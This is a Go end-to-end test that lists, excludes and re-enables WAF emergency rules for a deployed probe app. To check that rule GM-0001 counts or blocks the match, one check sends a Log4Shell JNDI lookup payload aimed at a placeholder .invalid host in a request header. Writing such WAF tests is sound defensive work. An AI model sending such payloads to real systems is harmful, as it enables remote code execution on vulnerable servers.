package journeys

import (
	"fmt"
	"net/http"
	"slices"
	"strings"
	"testing"
	"time"
)

// TestEdgeWAFEmergencyRules lists the Gregale WAF emergency rules an app of
// its own runs (ADR-20261202210153) and, when Gregale runs any, excludes the
// first one, checks the list shows it excluded, and includes it again. A
// rule id Gregale never issued is refused. Which rules run is the
// operator's: with none active the exclusion steps skip.
func TestEdgeWAFEmergencyRules(t *testing.T) {
	tg := needs(t, tierFull, true)
	t.Parallel()
	slug, base := tg.deployProbe(t, "waf-emergency")
	s := newStory(t)

	listDoc := func(t *testing.T) map[string]any {
		t.Helper()
		return object(t, tg.ok(t, time.Minute, "edge", "rule", "emergency", "list", "--app", slug).stdout)
	}
	list := func(t *testing.T) (rules []map[string]any, exclusions []string) {
		t.Helper()
		doc := listDoc(t)
		if raw, ok := field(doc, "rules").([]any); ok {
			for _, r := range raw {
				if m, ok := r.(map[string]any); ok {
					rules = append(rules, m)
				}
			}
		} else {
			t.Fatalf("list printed no rules array: %v", doc)
		}
		if raw, ok := field(doc, "exclusions").([]any); ok {
			for _, e := range raw {
				if id, ok := e.(string); ok {
					exclusions = append(exclusions, id)
				}
			}
		}
		return rules, exclusions
	}

	var rule string
	s.step("list", func(t *testing.T) {
		rules, exclusions := list(t)
		if len(exclusions) != 0 {
			t.Fatalf("a new app excludes %v", exclusions)
		}
		for _, r := range rules {
			if mode := str(r, "mode"); mode != "observe" && mode != "block" {
				t.Errorf("rule %s listed with mode %q", str(r, "id"), mode)
			}
			if !strings.HasPrefix(str(r, "id"), "GM-") {
				t.Errorf("rule id %q is not GM-NNNN", str(r, "id"))
			}
		}
		if len(rules) > 0 {
			rule = str(rules[0], "id")
		}
	})
	// A Log4Shell lookup in a header matches GM-0001 when Gregale runs it:
	// in observe the request is served and the match is counted on the
	// app's list; in block it gets 403.
	s.check("match_counted", func(t *testing.T) {
		rules, _ := list(t)
		i := slices.IndexFunc(rules, func(r map[string]any) bool { return str(r, "id") == "GM-0001" })
		if i < 0 {
			t.Skip("Gregale does not run GM-0001 now")
		}
		mode := str(rules[i], "mode")
		res := fetch(http.MethodGet, base+"/", map[string]string{"X-Api-Version": "${jndi:ldap://e2e.invalid/a}"})
		if res.err != nil {
			t.Fatalf("exploit request: %v", res.err)
		}
		if want := mode == "block"; (res.status == http.StatusForbidden) != want {
			t.Fatalf("GM-0001 in %s: exploit request got %d", mode, res.status)
		}
		eventually(t, "GM-0001 match counted", 3*time.Minute, 10*time.Second, func() (bool, string) {
			doc := listDoc(t)
			if m := str(doc, "matches"); m != "observed" {
				t.Skipf("match counts are %q on this deployment", m)
			}
			for _, r := range field(doc, "rules").([]any) {
				if m, ok := r.(map[string]any); ok && str(m, "id") == "GM-0001" {
					n := num(m, "observed") + num(m, "blocked")
					return n > 0, fmt.Sprintf("observed=%v blocked=%v", field(m, "observed"), field(m, "blocked"))
				}
			}
			return false, "GM-0001 not listed"
		})
	})
	s.check("unknown_rule_refused", func(t *testing.T) {
		res := tg.run(t, time.Minute, "edge", "rule", "emergency", "disable", "GM-9999", "--app", slug)
		if res.exit == 0 {
			t.Fatalf("excluding a rule Gregale never issued succeeded: %s", res.stdout)
		}
	})
	s.step("disable", func(t *testing.T) {
		if rule == "" {
			t.Skip("Gregale runs no emergency rule now; nothing to exclude")
		}
		tg.ok(t, time.Minute, "edge", "rule", "emergency", "disable", rule, "--app", slug)
		rules, exclusions := list(t)
		if !slices.Contains(exclusions, rule) {
			t.Fatalf("exclusions %v after disabling %s", exclusions, rule)
		}
		for _, r := range rules {
			if str(r, "id") == rule && field(r, "excluded") != true {
				t.Fatalf("%s not marked excluded: %v", rule, r)
			}
		}
	})
	s.step("enable", func(t *testing.T) {
		if rule == "" {
			t.Skip("Gregale runs no emergency rule now; nothing to include")
		}
		tg.ok(t, time.Minute, "edge", "rule", "emergency", "enable", rule, "--app", slug)
		if _, exclusions := list(t); slices.Contains(exclusions, rule) {
			t.Fatalf("%s still excluded after enabling: %v", rule, exclusions)
		}
	})
}
